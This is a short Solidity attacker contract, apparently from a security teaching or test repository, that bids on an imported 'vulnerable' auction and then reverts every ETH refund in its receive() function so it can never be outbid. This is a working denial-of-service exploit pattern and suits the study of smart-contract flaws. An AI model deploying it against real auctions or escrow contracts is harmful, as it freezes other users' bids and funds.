// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../vulnerable/DenialOfServiceVulnerable.sol";

contract DenialOfServiceAttack {
    DenialOfServiceVulnerable public auction;

    constructor(address _auction) {
        auction = DenialOfServiceVulnerable(_auction);
    }

    // Places a bid to become highestBidder
    function attackBid() external payable {
        auction.bid{value: msg.value}();
    }

    // Deliberately rejects all incoming ETH transfers to cause DoS
    receive() external payable {
        revert("I refuse ETH refunds!");
    }
}
